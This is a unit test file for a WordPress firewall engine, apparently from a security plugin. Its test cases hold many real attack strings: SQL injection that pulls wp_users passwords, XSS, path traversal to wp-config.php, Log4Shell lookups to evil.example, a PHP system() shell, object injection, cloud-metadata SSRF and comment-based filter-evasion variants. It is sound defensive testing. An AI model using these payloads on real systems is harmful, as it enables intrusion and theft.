<?php
namespace SWPH\Tests\Unit;

use SWPH\Firewall\BaseRules;
use SWPH\Firewall\Engine;
use SWPH\Firewall\Rule;
use SWPH\Firewall\Snapshot;
use SWPH\Rules\Keys;
use SWPH\Tests\TestCase;

/**
 * The firewall engine, its base rules and the rule compiler.
 */
class FirewallEngineTest extends TestCase {

	private function request( array $get = array(), array $post = array(), array $server = array(), array $cookies = array(), ?string $input = null ): array {
		return Snapshot::build(
			array_merge(
				array(
					'REQUEST_METHOD'  => $post ? 'POST' : 'GET',
					'REQUEST_URI'     => '/',
					'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36',
				),
				$server
			),
			$get,
			$post,
			$cookies,
			$input ?? ''
		);
	}

	private function blocked_by( array $request, bool $anon = true ): ?string {
		$result = Engine::check( $request, BaseRules::compiled(), $anon, 1800000000 );
		return $result['block']['rule'] ?? null;
	}

	public function test_every_base_rule_compiles(): void {
		$this->assertCount( count( BaseRules::all() ), BaseRules::compiled() );
	}

	/**
	 * @dataProvider attacks
	 */
	public function test_attacks_are_blocked( array $request, string $rule ): void {
		$this->assertSame( $rule, $this->blocked_by( $request ) );
	}

	public function attacks(): array {
		return array(
			'union select'            => array( $this->request( array( 'id' => '1 UNION ALL SELECT user_login,user_pass FROM wp_users' ) ), 'base-sqli-union' ),
			'union with comments'     => array( $this->request( array( 'id' => '1/**/UnIoN/**/SeLeCt/**/1,2' ) ), 'base-sqli-union' ),
			'double encoded union'    => array( $this->request( array( 'id' => '1%20union%20select%201' ) ), 'base-sqli-union' ),
			'union in cookie'         => array( $this->request( array(), array(), array(), array( 'pref' => "x' union select 1-- " ) ), 'base-sqli-union' ),
			'sleep'                   => array( $this->request( array( 'id' => "1' AND SLEEP(5)-- -" ) ), 'base-sqli-functions' ),
			'benchmark'               => array( $this->request( array( 'id' => '1 or benchmark(10000000,md5(1))' ) ), 'base-sqli-functions' ),
			'into outfile'            => array( $this->request( array( 'q' => "1 into outfile '/var/www/x.php'" ) ), 'base-sqli-functions' ),
			'information_schema'      => array( $this->request( array(), array( 'order' => '(select table_name from information_schema.tables)' ) ), 'base-sqli-schema' ),
			'tautology'               => array( $this->request( array( 'user' => "admin' or '1'='1" ) ), 'base-sqli-tautology' ),
			'script tag in query'     => array( $this->request( array( 's' => '<script>alert(1)</script>' ) ), 'base-xss-tags' ),
			'svg onload'              => array( $this->request( array( 'q' => '<svg/onload=alert(1)>' ) ), 'base-xss-tags' ),
			'encoded entity xss'      => array( $this->request( array( 'q' => '&lt;script&gt;alert(1)&lt;/script&gt;' ) ), 'base-xss-tags' ),
			'javascript url'          => array( $this->request( array( 'redirect_to' => 'javascript:alert(document.cookie)' ) ), 'base-xss-tags' ),
			'script tag in form'      => array( $this->request( array(), array( 'comment' => 'hi <script src=//evil.example/x.js></script>' ) ), 'base-xss-body' ),
			'onerror in form'         => array( $this->request( array(), array( 'name' => '<img src=x onerror=alert(1)>' ) ), 'base-xss-body' ),
			'json body xss'           => array( $this->request( array(), array(), array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ), array(), '{"title":"<script>alert(1)</script>"}' ), 'base-xss-body' ),
			'traversal'               => array( $this->request( array( 'file' => '../../../../wp-config.php' ) ), 'base-traversal' ),
			'etc passwd'              => array( $this->request( array( 'page' => '/etc/passwd' ) ), 'base-traversal' ),
			'windows traversal'       => array( $this->request( array( 'f' => '..\\..\\..\\windows\\win.ini' ) ), 'base-traversal' ),
			'php filter'              => array( $this->request( array( 'page' => 'php://filter/convert.base64-encode/resource=index' ) ), 'base-wrappers' ),
			'phar'                    => array( $this->request( array(), array( 'img' => 'phar:///tmp/x.phar' ) ), 'base-wrappers' ),
			'php code in query'       => array( $this->request( array( 'x' => '<?php system($_GET[c]); ?>' ) ), 'base-php-code' ),
			'eval in cookie'          => array( $this->request( array(), array(), array(), array( 'c' => 'eval(base64_decode("ZWNobyAx"))' ) ), 'base-php-code' ),
			'shellshock'              => array( $this->request( array(), array(), array( 'HTTP_USER_AGENT' => '() { :; }; /bin/bash -c "id"' ) ), 'base-shellshock' ),
			'log4shell'               => array( $this->request( array( 'x' => '${jndi:ldap://evil.example/a}' ) ), 'base-shellshock' ),
			'log4shell obfuscated'    => array( $this->request( array( 'x' => '${${lower:j}ndi:ldap://evil.example/a}' ) ), 'base-shellshock' ),
			'null byte'               => array( $this->request( array( 'file' => "image.jpg\0.php" ) ), 'base-null-crlf' ),
			'header injection'        => array( $this->request( array( 'r' => "x\r\nSet-Cookie: a=b" ) ), 'base-null-crlf' ),
			'sqlmap'                  => array( $this->request( array(), array(), array( 'HTTP_USER_AGENT' => 'sqlmap/1.7.2#stable (https://sqlmap.org)' ) ), 'base-scanners' ),
			'wp-config backup'        => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/wp-config.php.bak' ) ), 'base-probe-files' ),
			'dotenv'                  => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/blog/.env' ) ), 'base-probe-files' ),
			'git'                     => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/.git/' ) ), 'base-probe-files' ),
			'trace'                   => array( $this->request( array(), array(), array( 'REQUEST_METHOD' => 'TRACE' ) ), 'base-methods' ),
			'single column union'     => array( $this->request( array( 'id' => '1 union select user_pass from wp_users' ) ), 'base-sqli-union' ),
			'password-like branch'    => array( $this->request( array( 'f' => array( 'pass' => '1 union select 1,2' ) ) ), 'base-sqli-union' ),
			'pwd branch in json'      => array( $this->request( array(), array(), array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ), array(), '{"data":{"pwd":{"x":"../../../../etc/passwd"}}}' ), 'base-traversal' ),
			'sleep in form'           => array( $this->request( array(), array( 'id' => "1' AND SLEEP(5)-- -" ) ), 'base-sqli-form' ),
			'nested array param'      => array( $this->request( array( 'a' => array( 'b' => array( 'c' => '1 union select 1' ) ) ) ), 'base-sqli-union' ),
		);
	}

	/**
	 * Real requests that must never be blocked, including the false
	 * positives other firewalls are known for.
	 *
	 * @dataProvider normal_requests
	 */
	public function test_normal_requests_pass( array $request ): void {
		$this->assertNull( $this->blocked_by( $request ) );
	}

	public function normal_requests(): array {
		return array(
			'search'                     => array( $this->request( array( 's' => 'how to select a union representative' ) ) ),
			'search with quotes'         => array( $this->request( array( 's' => "O'Brien's \"best\" recipes" ) ) ),
			'search sleep film'          => array( $this->request( array( 's' => 'sleep (2010 film)' ) ) ),
			'search select from users'   => array( $this->request( array( 's' => 'select from our users guide' ) ) ),
			'search 1=1'                 => array( $this->request( array( 's' => 'is 1=1 always true' ) ) ),
			'search script'              => array( $this->request( array( 's' => 'javascript tutorial' ) ) ),
			'search eval'                => array( $this->request( array( 's' => 'eval results' ) ) ),
			'comment with code talk'     => array( $this->request( array(), array( 'comment' => 'Use the onload event and call system() in PHP. Also <b>bold</b> and <a href="https://example.com">links</a>.' ) ) ),
			'comment with javascript'    => array( $this->request( array(), array( 'comment' => 'I love JavaScript: it is fun.' ) ) ),
			'checkout'                   => array( $this->request( array( 'wc-ajax' => 'checkout' ), array( 'billing_first_name' => "D'Arcy", 'billing_address_1' => '12 Union Street, Select Park', 'order_comments' => 'Leave at door; ring 2x' ) ) ),
			'login with a strange password' => array( $this->request( array(), array( 'log' => 'admin', 'pwd' => "' or '1'='1 <script> ../../etc/passwd", 'rememberme' => 'forever' ), array( 'REQUEST_URI' => '/wp-login.php' ) ) ),
			'registration password'      => array( $this->request( array(), array( 'user_login' => 'sam', 'pass1' => 'union select', 'account_password' => '<script>' ) ) ),
			'utm and gclid'              => array( $this->request( array( 'utm_source' => 'newsletter', 'utm_campaign' => 'winter-sale', 'gclid' => 'Cj0KCQiA' ) ) ),
			'relative image path'        => array( $this->request( array( 'img' => '../images/logo.png' ) ) ),
			'url in query'               => array( $this->request( array( 'redirect_to' => 'https://example.com/wp-admin/?a=1' ) ) ),
			'data url text'              => array( $this->request( array( 's' => 'data science jobs' ) ) ),
			'rank math style json'       => array( $this->request( array(), array(), array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json', 'REQUEST_URI' => '/wp-json/rankmath/v1/updateMeta' ), array(), '{"title":"Union Select Pizza","description":"Best pizza in town"}' ) ),
			'elementor style post'       => array( $this->request( array(), array( 'action' => 'elementor_ajax', 'actions' => '{"save_builder":{"action":"save_builder","data":{"elements":[{"settings":{"title":"Hello"}}]}}}' ) ) ),
			'media search'               => array( $this->request( array(), array( 'action' => 'query-attachments', 'query' => array( 's' => 'logo 2024', 'posts_per_page' => '80' ) ) ) ),
			'googlebot'                  => array( $this->request( array(), array(), array( 'HTTP_USER_AGENT' => 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' ) ) ),
			'well known'                 => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/.well-known/acme-challenge/abc123' ) ) ),
			'env word in path'           => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/environment/green-energy/' ) ) ),
			'contact form plain english' => array( $this->request( array(), array( '_wpcf7' => '12', 'your-message' => "Hi, I wonder if sleep (or lack of it) matters. And benchmark (2024) results? Or select from the union of both lists; we'd like 1=1 meetings. Into outfile drawers please.", 'your-email' => 'a@example.com' ) ) ),
			'order notes'                => array( $this->request( array(), array( 'order_comments' => "Please don't ring; if sleep(ing) baby. Union St. entrance, select gate 2 from the left.", 'billing_company' => 'Union Select Ltd' ) ) ),
			'elementor form'             => array( $this->request( array(), array( 'action' => 'elementor_pro_forms_send_form', 'form_fields' => array( 'message' => 'Our office (the one on Union Road) is open; select a time & we will call.' ) ) ) ),
			'unicode'                    => array( $this->request( array( 's' => 'café — naïve ☕' ) ) ),
		);
	}

	/**
	 * @dataProvider hidden_attacks
	 */
	public function test_attacks_can_not_hide_in_the_body( string $input, array $server, string $rule ): void {
		$request = $this->request( array(), array(), array_merge( array( 'REQUEST_METHOD' => 'POST' ), $server ), array(), $input );
		$this->assertSame( $rule, $this->blocked_by( $request ) );
		$this->assertNull( $this->blocked_by( $request, false ), 'Not checked for people who can write posts.' );
	}

	public function hidden_attacks(): array {
		$sqli = '1 union select user_pass from wp_users';
		$form = 'id=' . rawurlencode( $sqli );
		$json = array( 'CONTENT_TYPE' => 'application/json' );
		return array(
			'json over 1 MB'          => array( (string) json_encode( array( 'pad' => str_repeat( 'a', 1100000 ), 'id' => $sqli ) ), $json, 'base-sqli-union' ),
			'json over the limit'     => array( '{"pad":"' . str_repeat( 'a', Snapshot::MAX_BODY ) . '","id":"' . $sqli . '"}', $json, 'base-limits' ),
			'after 5,001 values'      => array( (string) json_encode( array( 'pad' => array_fill( 0, 5001, 1 ), 'id' => $sqli ) ), $json, 'base-sqli-union' ),
			'after too many values'   => array( (string) json_encode( array( 'pad' => array_fill( 0, Snapshot::MAX_VALUES + 1, 1 ), 'id' => $sqli ) ), $json, 'base-limits' ),
			'form sent with PUT'      => array( $form, array( 'REQUEST_METHOD' => 'PUT', 'CONTENT_TYPE' => 'application/x-www-form-urlencoded; charset=UTF-8' ), 'base-sqli-union' ),
			'form sent with PATCH'    => array( $form, array( 'REQUEST_METHOD' => 'PATCH', 'CONTENT_TYPE' => 'Application/X-WWW-Form-Urlencoded' ), 'base-sqli-union' ),
			'form without a type'     => array( $form, array( 'REQUEST_METHOD' => 'PUT' ), 'base-sqli-union' ),
			'method renamed'          => array( $form, array( 'REQUEST_METHOD' => 'GET', 'HTTP_X_HTTP_METHOD_OVERRIDE' => 'PUT', 'CONTENT_TYPE' => 'application/x-www-form-urlencoded' ), 'base-sqli-union' ),
			'form that is also json'  => array( '{"password":"&' . $form . '&"}', array( 'REQUEST_METHOD' => 'PUT', 'CONTENT_TYPE' => 'application/x-www-form-urlencoded; a=json' ), 'base-sqli-union' ),
			'behind a long comment'   => array( (string) json_encode( array( 'id' => '1 union/*' . str_repeat( 'a', 300000 ) . '*/select 1' ) ), $json, 'base-sqli-union' ),
			'behind many stars'       => array( (string) json_encode( array( 'id' => '1 union/*' . str_repeat( '*', 300000 ) . '*/select 1' ) ), $json, 'base-sqli-union' ),
			'type without a slash'    => array( $form, array( 'REQUEST_METHOD' => 'PUT', 'CONTENT_TYPE' => 'json' ), 'base-sqli-union' ),
			'json with another type'  => array( '{"id":"' . $sqli . '"}', array( 'CONTENT_TYPE' => 'application/xml' ), 'base-sqli-union' ),
			'empty json key'          => array( '{"id":"' . $sqli . '","":{"id":"ok"}}', $json, 'base-sqli-union' ),
			'nested name twice'       => array( '{"id":{"b":"' . $sqli . '"},"id[b]":"ok"}', $json, 'base-sqli-union' ),
			'password in empty key'   => array( '{"":{"password":"' . $sqli . '"}}', $json, 'base-sqli-union' ),
			'json sent as text'       => array( '{"id":"' . $sqli . '"}', array( 'CONTENT_TYPE' => 'text/plain' ), 'base-sqli-union' ),
			'escaped json as text'    => array( '{"id":"1 \\u0075nion select 1"}', array( 'CONTENT_TYPE' => 'text/plain;charset=UTF-8' ), 'base-sqli-union' ),
		);
	}

	/**
	 * @dataProvider normal_bodies
	 */
	public function test_normal_large_and_unusual_bodies_pass( string $input, array $server ): void {
		$this->assertNull( $this->blocked_by( $this->request( array(), array(), array_merge( array( 'REQUEST_METHOD' => 'POST' ), $server ), array(), $input ) ) );
	}

	public function normal_bodies(): array {
		return array(
			'3 MB photo in json'   => array( (string) json_encode( array( 'image' => 'data:image/png;base64,' . base64_encode( str_repeat( "\x89PNG", 600000 ) ) ) ), array( 'CONTENT_TYPE' => 'application/json' ) ),
			'webhook, 2,000 lines' => array( (string) json_encode( array( 'items' => array_fill( 0, 2000, array( 'sku' => 'A-1', 'qty' => 2 ) ) ) ), array( 'CONTENT_TYPE' => 'application/json; charset=utf-8' ) ),
			'form sent with PUT'   => array( 'title=Union+Street&note=Select+gate+2', array( 'REQUEST_METHOD' => 'PUT', 'CONTENT_TYPE' => 'application/x-www-form-urlencoded' ) ),
			'plain text beacon'    => array( 'page=/shop&time=12', array( 'CONTENT_TYPE' => 'text/plain;charset=UTF-8' ) ),
			'large file upload'    => array( str_repeat( 'x', Snapshot::MAX_BODY + 1 ), array( 'REQUEST_METHOD' => 'PUT', 'CONTENT_TYPE' => 'application/octet-stream' ) ),
		);
	}

	public function test_password_fields_in_a_put_form_are_not_read(): void {
		$request = $this->request( array(), array(), array( 'REQUEST_METHOD' => 'PUT', 'CONTENT_TYPE' => 'application/x-www-form-urlencoded' ), array(), 'password=secret&email=a%40example.com' );
		$this->assertSame( array( 'email' => 'a@example.com' ), $request['body'] );
	}

	/**
	 * @dataProvider wordpress_attacks
	 */
	public function test_wordpress_attacks_match( array $request, string $rule ): void {
		$this->assertSame( $rule, $this->blocked_by( $request ) );
	}

	public function wordpress_attacks(): array {
		$json   = array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' );
		$object = 'O:8:"stdClass":1:{s:1:"a";s:1:"b";}';
		return array(
			'capabilities in a form'    => array( $this->request( array(), array( 'wp_capabilities' => array( 'administrator' => '1' ) ) ), 'base-wp-roles' ),
			'capabilities in capitals'  => array( $this->request( array(), array( 'wp_CapabiliTies' => 'x' ) ), 'base-wp-roles' ),
			'capabilities with accents' => array( $this->request( array(), array( "wp_c\u{e0}pabilit\u{ee}es" => array( 'x' => '1' ) ) ), 'base-wp-roles' ),
			'capabilities, own prefix'  => array( $this->request( array(), array( 'meta' => array( 'site7_capabilities' => array( 'administrator' => 'true' ) ) ) ), 'base-wp-roles' ),
			'capabilities as meta key'  => array( $this->request( array(), array( 'meta_key' => 'wp_2_capabilities' ) ), 'base-wp-meta-key' ),
			'capabilities, any accent'  => array( $this->request( array(), array( "wp_capabili\u{165}ies" => 'x' ) ), 'base-wp-roles' ),
			'capabilities, soft hyphen' => array( $this->request( array(), array( "wp_capa\u{ad}bilities" => 'x' ) ), 'base-wp-roles' ),
			'capabilities, hidden start' => array( $this->request( array(), array( "\u{ad}wp_capabilities" => 'x' ) ), 'base-wp-roles' ),
			'capabilities, control'     => array( $this->request( array(), array(), $json, array(), '{"wp_capa\u0001bilities":"x"}' ), 'base-wp-roles' ),
			'capabilities, full width'  => array( $this->request( array(), array( 'ｗｐ_ｃａｐａｂｉｌｉｔｉｅｓ' => 'x' ) ), 'base-wp-roles' ),
			'role in padded json field' => array( $this->request( array(), array( 'data' => str_repeat( ' ', 90 ) . '{"role":"administrator"}' ) ), 'base-wp-admin-role' ),
			'config through /proc'      => array( $this->request( array( 'file' => str_repeat( '/proc/self/root', 30 ) . '/srv/wp-config.php' ) ), 'base-config-path' ),
			'capabilities, space'       => array( $this->request( array(), array(), $json, array(), '{"wp_capabilities ":{"x":1}}' ), 'base-wp-roles' ),
			'admin role with padding'   => array( $this->request( array(), array( 'role' => ' administrator!' ) ), 'base-wp-admin-role' ),
			'admin role in json field'  => array( $this->request( array(), array( 'data' => '{"user":{"role":"administrator"}}' ) ), 'base-wp-admin-role' ),
			'escaped php object'        => array( $this->request( array(), array( 'data' => addslashes( $object ) ) ), 'base-php-object' ),
			'broken base64 object'      => array( $this->request( array(), array( 'data' => '!' . base64_encode( $object ) ) ), 'base-php-object' ),
			'long base64 object'        => array( $this->request( array(), array( 'data' => base64_encode( str_repeat( 'a', 90001 ) . ';' . $object ) ) ), 'base-php-object' ),
			'config behind slashes'     => array( $this->request( array( 'file' => str_repeat( '/', 5000 ) . 'srv/wp-config.php' ) ), 'base-config-path' ),
			'config path in a form'     => array( $this->request( array(), array( 'file' => '/srv/site/wp-config.php' ) ), 'base-config-form' ),
			'upgrade behind dots'       => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/wp-content/' . str_repeat( './', 300 ) . 'upgrade/x.php' ) ), 'base-upgrade-folder' ),
			'cloud address with user'   => array( $this->request( array( 'url' => 'http://a@169.254.169.254./' ) ), 'base-cloud-metadata' ),
			'sleep in if, in a link'    => array( $this->request( array( 'fields' => 'IF(COUNT(*)!=-2,(SLEEP(5)),0)' ) ), 'base-sqli-functions' ),
			'sleep in if'               => array( $this->request( array(), array( 'fields' => 'IF(COUNT(*)!=-2,(SLEEP(5)),0)' ) ), 'base-sqli-form' ),
			'admin role in json'        => array( $this->request( array(), array(), $json, array(), '{"user":{"roles":["administrator"]}}' ), 'base-wp-admin-role' ),
			'admin role in a form'      => array( $this->request( array(), array( 'user_role' => 'administrator' ) ), 'base-wp-admin-role' ),
			'default role'              => array( $this->request( array(), array( 'option_name' => 'default_role', 'option_value' => 'administrator' ) ), 'base-wp-options' ),
			'open registration'         => array( $this->request( array(), array( 'settings' => array( 'users_can_register' => '1' ) ) ), 'base-wp-options' ),
			'site address'              => array( $this->request( array(), array(), $json, array(), '{"options":{"siteurl":"https://evil.example"}}' ), 'base-wp-options' ),
			'php object'                => array( $this->request( array(), array( 'data' => $object ) ), 'base-php-object' ),
			'php object in base64'      => array( $this->request( array(), array(), array(), array( 'cart' => base64_encode( $object ) ) ), 'base-php-object' ),
			'php object in an array'    => array( $this->request( array( 'd' => 'a:1:{i:0;' . $object . '}' ) ), 'base-php-object' ),
			'php code in a form'        => array( $this->request( array(), array( 'x' => '<?php echo 1;' ) ), 'base-php-form' ),
			'config by full path'       => array( $this->request( array( 'file' => '/home/site/public_html/wp-config.php' ) ), 'base-config-path' ),
			'config past a filter'      => array( $this->request( array( 'file' => '....//....//wp-config.php' ) ), 'base-config-path' ),
			'config by name'            => array( $this->request( array(), array( 'download' => 'wp-config.php' ) ), 'base-config-name' ),
			'cloud address'             => array( $this->request( array( 'url' => 'http://169.254.169.254/latest/meta-data/' ) ), 'base-cloud-metadata' ),
			'upgrade folder'            => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/wp-content/upgrade/wordpress-7/wordpress/wp-admin/setup-config.php' ) ), 'base-upgrade-folder' ),
			'union in a MySQL comment'  => array( $this->request( array( 'id' => '1 /*!50000union*/ /*!50000select*/ 1,2,3' ) ), 'base-sqli-comment' ),
			'union, no version'         => array( $this->request( array(), array( 'id' => '1 /*!union*/ all select 1' ) ), 'base-sqli-comment' ),
			'union, MariaDB comment'    => array( $this->request( array( 'id' => '1 /*M!100100 1 union all*/ select 1' ) ), 'base-sqli-comment' ),
			'union, comment in comment' => array( $this->request( array( 'id' => '1 /*!50000 /**/union*/ select 1' ) ), 'base-sqli-comment' ),
			'union, filled comment'     => array( $this->request( array( 'id' => '1 /*!50000' . str_repeat( ' 1 +', 50000 ) . ' 1 union*/ select 1' ) ), 'base-sqli-comment' ),
			'union, text in comment'    => array( $this->request( array( 'id' => "1 /*!50000 and '*/'='*/' union*/ select 1" ) ), 'base-sqli-comment' ),
			'union, comment not closed' => array( $this->request( array( 'id' => '1 /*!50000union select 1' ) ), 'base-sqli-comment' ),
			'sleep in a MySQL comment'  => array( $this->request( array(), array( 'id' => '1 and /*!50000sleep*/(5)' ) ), 'base-sqli-comment' ),
			'joiner in a comment'       => array( $this->request( array(), array( 'id' => "1'/*!and*/sleep(1)-- -" ) ), 'base-sqli-versions' ),
			'joiner, version'           => array( $this->request( array(), array( 'id' => "1'/*!50000or*/sleep(1)-- -" ) ), 'base-sqli-versions' ),
			'minus in a comment'        => array( $this->request( array(), array( 'id' => "1'/*!-*/sleep(1)-- -" ) ), 'base-sqli-versions' ),
			'joiner beside a newer one' => array( $this->request( array(), array( 'id' => "1'/*!50000and*//*!99999 x*/sleep(1)-- -" ) ), 'base-sqli-versions' ),
			'column in a comment'       => array( $this->request( array( 'id' => "0' union select/*!1*/,2" ) ), 'base-sqli-versions' ),
			'bracket in a comment'      => array( $this->request( array( 'id' => "1' or sleep/*!(1)*/" ) ), 'base-sqli-versions' ),
			'or in a comment'           => array( $this->request( array( 'id' => "1'/*!or*/1=1" ) ), 'base-sqli-versions' ),
			'short number in a comment' => array( $this->request( array(), array( 'id' => "1'-sleep(/*!1*/)" ) ), 'base-sqli-versions' ),
			'error function, comment'   => array( $this->request( array(), array( 'id' => "1 and updatexml/*!(1,1,1)*/" ) ), 'base-sqli-versions' ),
			'always true, comment'      => array( $this->request( array(), array( 'id' => "1 or/*!1=1*/" ) ), 'base-sqli-versions' ),
			'file write, comment'       => array( $this->request( array(), array( 'id' => "1 into/*!outfile*/ '/tmp/x'" ) ), 'base-sqli-versions' ),
			'sleep after a minus'       => array( $this->request( array(), array( 'id' => "1'-sleep(5)-'" ) ), 'base-sqli-form' ),
			'git folder file'           => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/.git/config' ) ), 'base-probe-files' ),
			'sleep in a subselect'      => array( $this->request( array(), array( 'id' => '1 AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)' ) ), 'base-sqli-form' ),
			'1 and 1=1'                 => array( $this->request( array( 'id' => '1 and 1=1' ) ), 'base-sqli-tautology' ),
			'chunked upload name'       => array( $this->request( array(), array( 'name' => 'shell.php' ) ), 'base-upload-rename' ),
		);
	}

	/**
	 * @dataProvider wordpress_normal
	 */
	public function test_normal_wordpress_forms_pass( array $request ): void {
		$this->assertNull( $this->blocked_by( $request ) );
	}

	public function wordpress_normal(): array {
		return array(
			'job title'            => array( $this->request( array(), array( 'role' => 'Office Administrator', 'position' => 'administrator' ) ) ),
			'customer sign-up'     => array( $this->request( array(), array( 'role' => 'customer', 'user_email' => 'a@example.com' ) ) ),
			'product capabilities' => array( $this->request( array(), array( 'product_capabilities' => array( 'wifi', 'bluetooth' ), 'our_capabilities' => 'Printing' ) ) ),
			'plain array'          => array( $this->request( array(), array( 'cart' => 'a:1:{s:3:"sku";s:3:"A-1";}' ) ) ),
			'time in a message'    => array( $this->request( array(), array( 'message' => 'Our ratio is O:8 and C:11: see "notes":2: thanks' ) ) ),
			'search for config'    => array( $this->request( array( 's' => 'wp-config.php' ) ) ),
			'search for a path'    => array( $this->request( array( 'product_search' => '/wp-config.php' ) ) ),
			'search for a key'     => array( $this->request( array( 's' => 'wp_capabilities' ) ) ),
			'job role, capital'    => array( $this->request( array(), array( 'role' => 'Administrator' ) ) ),
			'field names, Cyrillic' => array( $this->request( array(), array( 'имя_пользователя' => 'x', 'фио_руководителя' => 'x' ) ) ),
			'field names, Asian'   => array( $this->request( array(), array( '氏名_ふりがなをにゅうりょく' => 'x', 'họ_tên_khách_hàng' => 'x' ) ) ),
			'hours in a message'   => array( $this->request( array(), array( 'message' => 'My day: work (8), sleep (8), gym (1).' ) ) ),
			'short tag by chance'  => array( $this->request( array(), array( 'photo' => 'data:image/jpeg;base64,' . base64_encode( "\x89ab<?=\x91\xf2\x03\x88\x01\x99zz" ) ) ) ),
			'sleep in a message'   => array( $this->request( array(), array( 'message' => 'I lost (sleep (8 hours) and more), then sleep.' ) ) ),
			'sleep in quotes'      => array( $this->request( array(), array( 'message' => 'Our band "sleep(8)" plays at 9. I saw "sleep (2)" too.' ) ) ),
			'sleep in a tag'       => array( $this->request( array(), array( 'message' => '<a href="https://example.com/">sleep(5)</a> or <code class="php">sleep(5);</code>' ) ) ),
			'sleep in a link, licence' => array( $this->request( array(), array( 'message' => '/*! x */ <a href="#">sleep(5)</a>' ) ) ),
			'hours, joined'        => array( $this->request( array(), array( 'message' => 'work(8)+sleep(8)+gym(1)' ) ) ),
			'licence in a style'   => array( $this->request( array(), array( 'css' => '/*! normalize.css v8 */ button,input,select{margin:0} select:focus{} /* end */' ) ) ),
			'licence in a script'  => array( $this->request( array(), array( 'code' => '/*! jQuery v3.7.1 | (c) OpenJS */ /*! Select2 4.0 */ a{}' ) ) ),
			'git in a name'        => array( $this->request( array(), array(), array( 'REQUEST_URI' => '/why-we-left.github/' ) ) ),
			'numbered password'    => array( $this->request( array(), array( 'user_password-9' => '<script>x' ) ) ),
			'question on config'   => array( $this->request( array(), array( 'comment' => 'Where is /var/www/html/wp-config.php on my server?' ) ) ),
			'link to a config doc' => array( $this->request( array(), array( 'url' => 'https://example.com/docs/wp-config.php' ) ) ),
			'option in a shop'     => array( $this->request( array(), array( 'option_name' => 'colour', 'options' => array( 'size' => 'L', 'home' => array( 'x' => '' ) ) ) ) ),
			'base64 photo'         => array( $this->request( array(), array( 'signature' => base64_encode( str_repeat( "\x89PNG\r\n", 300 ) ) ) ) ),
			'search with numbers'  => array( $this->request( array( 's' => '2 and 3 = 5' ) ) ),
			'person name'          => array( $this->request( array(), array( 'name' => 'Philip Phelps', 'file_name' => 'cv.pdf' ) ) ),
		);
	}

	/**
	 * @dataProvider upload_names
	 */
	public function test_uploads_are_judged_by_name( $name, bool $blocked ): void {
		$request = Snapshot::build( array( 'REQUEST_METHOD' => 'POST', 'REQUEST_URI' => '/' ), array(), array( 'action' => 'x' ), array(), '', array( 'doc' => array( 'name' => $name, 'tmp_name' => is_array( $name ) ? array_fill( 0, count( $name ), '' ) : '' ) ) );
		$this->assertSame( $blocked ? 'base-upload-code' : null, $this->blocked_by( $request ) );
	}

	public function upload_names(): array {
		return array(
			array( 'shell.php', true ),
			array( 'shell.PhP7', true ),
			array( 'Screenshot wp-login.php error.png', false ),
			array( 'shell.phtml', true ),
			array( 'shell.php ', true ),
			array( "shell.php\0.jpg", true ),
			array( 'shell.php%00.jpg', true ),
			array( 'shell.php::$DATA', true ),
			array( '.htaccess', true ),
			array( '.user.ini', true ),
			array( array( 'ok.jpg', 'shell.phar' ), true ),
			array( 'photo.jpg', false ),
			array( 'php-notes.pdf', false ),
			array( 'my.phpstorm.settings.zip', false ),
			array( 'report.final.v2.docx', false ),
			array( array( 'a.png', 'b.heic' ), false ),
		);
	}

	public function test_a_double_ending_watches_first(): void {
		$request          = $this->request();
		$request['files'] = array( 'file[doc]' => 'shell.php.jpg' );
		$this->assertSame( 'base-upload-double', $this->blocked_by( $request ) );
		$this->assertContains( 'base-upload-double', BaseRules::watched() );
	}

	public function test_php_inside_a_photo_is_only_logged(): void {
		$request             = $this->request();
		$request['filedata'] = array( 'file[doc]' => "\xff\xd8\xff <?php echo 1;" );
		$result              = Engine::check( $request, BaseRules::compiled(), true, 1800000000 );
		$this->assertNull( $result['block'] );
		$this->assertSame( 'base-upload-hidden', $result['log'][0]['rule'] );
	}

	public function test_a_harmless_body_value_can_not_hide_the_one_in_the_link(): void {
		$json = array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' );
		$rule = Rule::compile( $this->feed_rule( array( 'action' => 'block', 'where' => array( 'params' => array( 'action' => '^bad_save$' ) ), 'targets' => array( 'param:file' ), 'pattern' => '\\.\\./' ), array( 'exploited' => true ) ), 'feed' );
		$hit  = Engine::check( $this->request( array( 'action' => 'bad_save', 'file' => '../x' ), array(), $json, array(), '{"action":"fine","file":"fine"}' ), array( $rule ), true, 1800000000 );
		$this->assertSame( 'param:file', $hit['block']['target'] ?? null );
		$miss = Engine::check( $this->request( array( 'action' => 'other', 'file' => '../x' ), array(), $json, array(), '{"action":"fine","file":"fine"}' ), array( $rule ), true, 1800000000 );
		$this->assertNull( $miss['block'] );
	}

	public function test_json_php_read_as_a_form_is_read_as_json_too(): void {
		$body    = '{"id":"1 union select user_pass from wp_users"}';
		$request = $this->request( array(), array( '{"id":"1_union_select_user_pass_from_wp_users"}' => '' ), array( 'CONTENT_TYPE' => 'application/x-www-form-urlencoded' ), array(), $body );
		$this->assertSame( 'base-sqli-union', $this->blocked_by( $request ) );
	}

	public function test_a_name_sent_twice_is_checked_by_a_named_rule_both_times(): void {
		$rule    = Rule::compile( $this->feed_rule( array( 'action' => 'block', 'targets' => array( 'param:file' ), 'pattern' => '\\.\\./' ), array( 'exploited' => true ) ), 'feed' );
		$request = $this->request( array(), array(), array( 'REQUEST_METHOD' => 'PUT' ), array(), '{"a":"&file=fine&","file":"../x"}' );
		$this->assertNotNull( Engine::check( $request, array( $rule ), true, 1800000000 )['block'] );
	}

	/**
